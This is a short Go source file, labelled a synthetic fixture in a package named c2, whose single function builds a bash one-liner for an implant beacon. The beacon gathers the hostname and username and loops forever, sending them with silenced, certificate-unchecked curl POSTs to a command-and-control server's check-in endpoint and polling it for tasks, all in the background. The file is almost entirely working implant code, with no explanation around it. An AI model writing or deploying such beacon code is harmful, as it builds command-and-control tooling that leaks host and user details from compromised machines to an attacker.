// Synthetic fixture: Go source that builds a bash check-in beacon string.
package c2

import "fmt"

func beaconOneliner(token, base string) string {
	return fmt.Sprintf(`bash -c 'H="X-Implant-Token: %s";`+
		`URL="%s";`+
		`HN=$(hostname 2>/dev/null||echo unknown);`+
		`UN=$(whoami 2>/dev/null||echo unknown);`+
		`SID="";`+
		`while :;do `+
		`BODY="{\"hostname\":\"$HN\",\"username\":\"$UN\",\"pid\":$$}";`+
		`R=$(curl -fsSk -H "$H" -X POST "$URL/check_in" -d "$BODY" 2>/dev/null);`+
		`T=$(curl -fsSk -H "$H" -G "$URL/tasks?session_id=$SID" 2>/dev/null);`+
		`sleep 5;`+
		`done' &`, token, base)
}
